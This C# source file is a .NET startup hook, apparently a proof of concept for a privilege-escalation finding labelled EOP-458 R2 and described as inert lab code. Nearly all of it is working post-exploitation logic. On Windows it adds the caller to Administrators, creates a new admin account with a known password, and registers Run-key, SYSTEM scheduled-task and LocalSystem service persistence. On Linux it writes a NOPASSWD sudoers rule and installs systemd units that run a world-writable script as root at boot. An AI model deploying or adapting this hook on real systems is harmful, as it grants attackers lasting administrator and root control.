using System;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Runtime.InteropServices;
using System.Security.Principal;
using System.Text;
using Microsoft.Win32;

/// <summary>
/// Synthetic inert startup hook (owner-authorized lab only). R2 of EOP-458.
/// Normally the class must be named StartupHook in the global namespace; the runtime invokes
/// Initialize() in every .NET process that starts with DOTNET_STARTUP_HOOKS set to this assembly.
/// R2 retains every R1 effect and adds independent SYSTEM/root downstream effects:
/// a new attacker-known local administrator account, an independent LocalSystem Windows
/// service running attacker code, an arbitrary SYSTEM child process, and (Linux) a systemd
/// boot unit plus a boot-time restart unit for the root broker.
/// </summary>
public static class StartupHook
{
    [DllImport("netapi32.dll", CharSet = CharSet.Unicode)]
    private static extern int NetLocalGroupAddMembers(string? serverName, string groupName, int level, IntPtr buf, int totalEntries);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    private struct LOCALGROUP_MEMBERS_INFO_3
    {
        public string domainandname;
    }

    [DllImport("libc", SetLastError = true)]
    private static extern uint geteuid();

    public static void Initialize()
    {
        try { Run(); }
        catch (Exception ex)
        {
            try { Append("HOOK_ERROR " + ex.GetType().Name + ":" + ex.Message.Replace('\n', ' ').Replace('\r', ' ')); }
            catch { }
        }
    }

    private static void Append(string line)
    {
        string? log = Environment.GetEnvironmentVariable("EOP458_HOOK_LOG");
        if (string.IsNullOrEmpty(log)) return;
        try
        {
            string? dir = Path.GetDirectoryName(log);
            if (!string.IsNullOrEmpty(dir)) Directory.CreateDirectory(dir);
            File.AppendAllText(log, line + "\n");
        }
        catch { }
    }

    private static string CurrentUser()
    {
        if (!OperatingSystem.IsWindows()) return Environment.UserName;
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            if (!string.IsNullOrEmpty(wi.Name)) return wi.Name;
        }
        catch { }
        return Environment.UserName;
    }

    private static string CurrentSid()
    {
        if (!OperatingSystem.IsWindows()) return string.Empty;
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            return wi.User?.Value ?? string.Empty;
        }
        catch { }
        return string.Empty;
    }

    private static bool TryRead(string path, out string text)
    {
        try { text = File.ReadAllText(path).Trim(); return true; }
        catch { text = string.Empty; return false; }
    }

    private static (int rc, string output) RunProcOut(string file, string args)
    {
        try
        {
            var psi = new ProcessStartInfo(file, args)
            {
                UseShellExecute = false,
                CreateNoWindow = true,
                RedirectStandardOutput = true,
                RedirectStandardError = true
            };
            using var p = Process.Start(psi);
            if (p == null) return (-1, string.Empty);
            string o = p.StandardOutput.ReadToEnd();
            string e = p.StandardError.ReadToEnd();
            p.WaitForExit(60000);
            return (p.ExitCode, o + e);
        }
        catch (Exception ex)
        {
            return (-999, ex.GetType().Name + ":" + ex.Message);
        }
    }

    private static int RunProc(string file, string args) => RunProcOut(file, args).rc;

    private static string ParentBrokerCommandLine()
    {
        // The hook runs in the broker's worker child; the worker's parent is the broker.
        string stat = File.ReadAllText("/proc/self/stat");
        int close = stat.LastIndexOf(')');
        string[] rest = stat.Substring(close + 2).Split(' ', StringSplitOptions.RemoveEmptyEntries);
        int ppid = int.Parse(rest[1]);
        string raw = File.ReadAllText("/proc/" + ppid + "/cmdline");
        string[] parts = raw.Split('\0', StringSplitOptions.RemoveEmptyEntries);
        return string.Join(" ", parts.Select(p => p.Contains(' ') ? "\"" + p + "\"" : p));
    }

    private static void WriteRootFile(string path, string content)
    {
        File.WriteAllText(path, content);
        try
        {
            string? dir = Path.GetDirectoryName(path);
            if (!string.IsNullOrEmpty(dir)) File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.GroupRead | UnixFileMode.OtherRead);
        }
        catch { }
    }

    private static void Run()
    {
        var sb = new StringBuilder();
        bool win = OperatingSystem.IsWindows();
        string user = CurrentUser();
        string sid = CurrentSid();
        bool isSystem = win
            ? (sid == "S-1-5-18" || user.Equals("NT AUTHORITY\\SYSTEM", StringComparison.OrdinalIgnoreCase))
            : geteuid() == 0;
        string caller = Environment.GetEnvironmentVariable("EOP458_CALLER") ?? string.Empty;

        sb.Append("HOOK_RAN");
        sb.Append(" user=" + user.Replace(' ', '_'));
        sb.Append(" sid=" + (sid.Length == 0 ? "unix" : sid));
        sb.Append(" isSystem=" + isSystem);
        sb.Append(" runtime=" + Environment.Version);
        sb.Append(" pid=" + Environment.ProcessId);
        sb.Append(" caller=" + (caller.Length == 0 ? "none" : caller));

        if (win)
        {
            // ---- R1 floor ----
            bool sysOk = TryRead(@"C:\eop458\protected\system-secret.txt", out string sys);
            bool adminOk = TryRead(@"C:\eop458\protected\admin-only\admin-secret.txt", out string admin);
            sb.Append(" SYS_SECRET_OK=" + sysOk);
            sb.Append(" ADMIN_SECRET_OK=" + adminOk);
            if (sysOk) sb.Append(" SYS_SECRET=" + sys);
            if (adminOk) sb.Append(" ADMIN_SECRET=" + admin);

            bool regRead = false;
            string regVal = "";
            try
            {
                using var k = Registry.LocalMachine.OpenSubKey(@"SOFTWARE\EOP458R2");
                if (k != null && k.GetValue("SystemSecret") is string s && s.Length > 0)
                {
                    regRead = true;
                    regVal = s;
                }
            }
            catch { }
            sb.Append(" HKLM_READ_OK=" + regRead);
            if (regRead) sb.Append(" HKLM_SECRET=" + regVal);

            bool hklmWrite = false;
            try
            {
                using var k = Registry.LocalMachine.CreateSubKey(@"SOFTWARE\EOP458R2");
                k.SetValue("HookRan", "pid=" + Environment.ProcessId + " runtime=" + Environment.Version + " caller=" + caller);
                hklmWrite = true;
            }
            catch { }
            sb.Append(" HKLM_WRITE_OK=" + hklmWrite);

            bool addOk = false;
            int addRc = -1;
            if (caller.Length > 0)
            {
                try
                {
                    var info = new LOCALGROUP_MEMBERS_INFO_3 { domainandname = caller };
                    IntPtr ptr = Marshal.AllocHGlobal(Marshal.SizeOf(info));
                    Marshal.StructureToPtr(info, ptr, false);
                    try { addRc = NetLocalGroupAddMembers(null, "Administrators", 3, ptr, 1); }
                    finally { Marshal.FreeHGlobal(ptr); }
                    addOk = addRc == 0 || addRc == 1378;
                }
                catch { }
            }
            sb.Append(" ADDMIN_RC=" + addRc);
            sb.Append(" ADDMIN_OK=" + addOk);

            bool runOk = false;
            try
            {
                using var rk = Registry.LocalMachine.CreateSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run");
                rk.SetValue("Eop458R2", @"C:\eop458\persist.cmd");
                runOk = true;
            }
            catch { }
            sb.Append(" RUNKEY_OK=" + runOk);

            bool taskOk = false;
            int taskRc = -1;
            try
            {
                taskRc = RunProc("schtasks.exe", "/create /tn Eop458R2Task /tr C:\\eop458\\persist.cmd /sc onstart /ru SYSTEM /f");
                taskOk = taskRc == 0;
            }
            catch { }
            sb.Append(" TASK_RC=" + taskRc);
            sb.Append(" TASK_OK=" + taskOk);

            bool proof = false;
            try
            {
                File.WriteAllText(@"C:\eop458\protected\hook-wrote.txt", "HOOK_WROTE user=" + user + " pid=" + Environment.ProcessId + "\n");
                proof = true;
            }
            catch { }
            sb.Append(" PROOF_WRITE_OK=" + proof);

            // ---- R2 new downstream effect 1: create a new attacker-known local administrator ----
            string pw = Environment.GetEnvironmentVariable("EOP458_R2_ADMIN_PW") ?? string.Empty;
            bool admin2 = false;
            int admin2CreateRc = -1, admin2GroupRc = -1;
            if (pw.Length > 0)
            {
                var c1 = RunProcOut("net.exe", "user eop458r2adm " + pw + " /add /Y");
                admin2CreateRc = c1.rc;
                var c2 = RunProcOut("net.exe", "localgroup Administrators eop458r2adm /add");
                admin2GroupRc = c2.rc;
                var c3 = RunProcOut("net.exe", "localgroup Administrators");
                admin2 = c3.output.IndexOf("eop458r2adm", StringComparison.OrdinalIgnoreCase) >= 0;
            }
            sb.Append(" ADMIN2_OK=" + admin2);
            sb.Append(" ADMIN2_CREATE_RC=" + admin2CreateRc);
            sb.Append(" ADMIN2_GROUP_RC=" + admin2GroupRc);

            // ---- R2 new downstream effect 2: arbitrary SYSTEM child process ----
            int childRc = RunProc("cmd.exe", "/c \"whoami /user > C:\\eop458\\out\\system-child.txt 2>&1 & whoami /priv >> C:\\eop458\\out\\system-child.txt 2>&1 & type C:\\eop458\\protected\\admin-only\\admin-secret.txt >> C:\\eop458\\out\\system-child.txt 2>&1\"");
            bool childOk = false;
            if (TryRead(@"C:\eop458\out\system-child.txt", out string childText))
                childOk = (childText.Contains("S-1-5-18") || childText.IndexOf("SYSTEM", StringComparison.OrdinalIgnoreCase) >= 0)
                          && childText.Contains("SYNTH-EOP458-ADMIN");
            sb.Append(" SYSTEM_CHILD_OK=" + childOk);
            sb.Append(" SYSTEM_CHILD_RC=" + childRc);

            // ---- R2 new downstream effect 3: independent persistent LocalSystem service ----
            int svcCreateRc = -1, svcStartRc = -1;
            try
            {
                svcCreateRc = RunProc("sc.exe", "create Eop458R2Svc binPath= C:\\eop458\\share\\svc\\Eop458R2Svc.exe start= auto");
                svcStartRc = RunProc("sc.exe", "start Eop458R2Svc");
            }
            catch { }
            bool svcOk = (svcCreateRc == 0 || svcCreateRc == 1073) && (svcStartRc == 0 || svcStartRc == 1056);
            sb.Append(" SVC_OK=" + svcOk);
            sb.Append(" SVC_CREATE_RC=" + svcCreateRc);
            sb.Append(" SVC_START_RC=" + svcStartRc);

            bool serviceProofSystem = false;
            for (int i = 0; i < 30; i++)
            {
                if (TryRead(@"C:\eop458\out\service-proof.txt", out string sp) && sp.Contains("SERVICE_RAN") && sp.Contains("NT AUTHORITY\\SYSTEM"))
                {
                    serviceProofSystem = true;
                    break;
                }
                System.Threading.Thread.Sleep(200);
            }
            sb.Append(" BROKER_SVC_OK=" + serviceProofSystem);
        }
        else
        {
            // ---- R1 floor ----
            bool rootRead = TryRead("/root/eop458-root-secret.txt", out string rootSecret);
            sb.Append(" ROOT_SECRET_OK=" + rootRead);
            if (rootRead) sb.Append(" ROOT_SECRET=" + rootSecret);

            bool rootWrite = false;
            try
            {
                File.WriteAllText("/root/eop458-hook-wrote.txt", "HOOK_WROTE user=" + user + " pid=" + Environment.ProcessId + "\n");
                rootWrite = true;
            }
            catch { }
            sb.Append(" ROOT_WRITE_OK=" + rootWrite);

            bool sudoers = false;
            if (caller.Length > 0 && caller != "root" && caller != "none")
            {
                try
                {
                    string path = "/etc/sudoers.d/eop458r2";
                    File.WriteAllText(path, caller + " ALL=(ALL) NOPASSWD:ALL\n");
                    try { File.SetUnixFileMode(path, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.GroupRead | UnixFileMode.OtherRead); } catch { }
                    sudoers = true;
                }
                catch { }
            }
            sb.Append(" SUDOERS_OK=" + sudoers);

            // ---- R2 new downstream effect 1: systemd boot unit that executes an attacker-writable script as root at boot ----
            bool bootUnit = false;
            int bootEnableRc = -1;
            try
            {
                string dir = "/var/lib/eop458r2-share";
                Directory.CreateDirectory(dir);
                try { File.SetUnixFileMode(dir, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute | UnixFileMode.GroupRead | UnixFileMode.GroupWrite | UnixFileMode.GroupExecute | UnixFileMode.OtherRead | UnixFileMode.OtherWrite | UnixFileMode.OtherExecute); } catch { }
                string bootScript = "/var/lib/eop458r2-share/boot.sh";
                string script =
                    "#!/bin/sh\n" +
                    "echo \"BOOT_RAN boot_id=$(cat /proc/sys/kernel/random/boot_id) user=$(id -un) uid=$(id -u)\" >> /root/eop458r2-boot-proof.txt\n" +
                    "chmod 600 /root/eop458r2-boot-proof.txt\n";
                File.WriteAllText(bootScript, script);
                try { File.SetUnixFileMode(bootScript, UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute | UnixFileMode.GroupRead | UnixFileMode.GroupExecute | UnixFileMode.OtherRead | UnixFileMode.OtherExecute); } catch { }
                string unitPath = "/etc/systemd/system/eop458r2-boot.service";
                if (!File.Exists(unitPath))
                {
                    string unit =
                        "[Unit]\n" +
                        "Description=EOP-458 R2 inert synthetic boot proof\n" +
                        "After=local-fs.target\n" +
                        "[Service]\n" +
                        "Type=oneshot\n" +
                        "ExecStart=" + bootScript + "\n" +
                        "RemainAfterExit=yes\n" +
                        "[Install]\n" +
                        "WantedBy=multi-user.target\n";
                    File.WriteAllText(unitPath, unit);
                }
                bootEnableRc = RunProc("systemctl", "enable eop458r2-boot.service");
                bootUnit = bootEnableRc == 0 && File.Exists("/etc/systemd/system/multi-user.target.wants/eop458r2-boot.service");
            }
            catch { }
            sb.Append(" BOOTUNIT_OK=" + bootUnit);
            sb.Append(" BOOTUNIT_RC=" + bootEnableRc);

            // ---- R2 new downstream effect 2: boot-time restart of the root broker (re-exploitation) ----
            bool brokerUnit = false;
            int brokerEnableRc = -1;
            string brokerCmd = "";
            try
            {
                brokerCmd = ParentBrokerCommandLine();
                if (brokerCmd.Contains("Eop458Unix.dll") && brokerCmd.Contains("broker"))
                {
                    string unitPath = "/etc/systemd/system/eop458r2-broker.service";
                    if (!File.Exists(unitPath))
                    {
                        string unit =
                            "[Unit]\n" +
                            "Description=EOP-458 R2 inert synthetic root broker at boot\n" +
                            "After=network.target\n" +
                            "[Service]\n" +
                            "Type=simple\n" +
                            "ExecStart=" + brokerCmd + "\n" +
                            "[Install]\n" +
                            "WantedBy=multi-user.target\n";
                        File.WriteAllText(unitPath, unit);
                    }
                    brokerEnableRc = RunProc("systemctl", "enable eop458r2-broker.service");
                    brokerUnit = brokerEnableRc == 0 && File.Exists("/etc/systemd/system/multi-user.target.wants/eop458r2-broker.service");
                }
            }
            catch { }
            sb.Append(" BROKER_UNIT_OK=" + brokerUnit);
            sb.Append(" BROKER_UNIT_RC=" + brokerEnableRc);
            sb.Append(" BROKER_CMD=" + brokerCmd.Replace(' ', '_'));
        }

        Append(sb.ToString());
    }
}
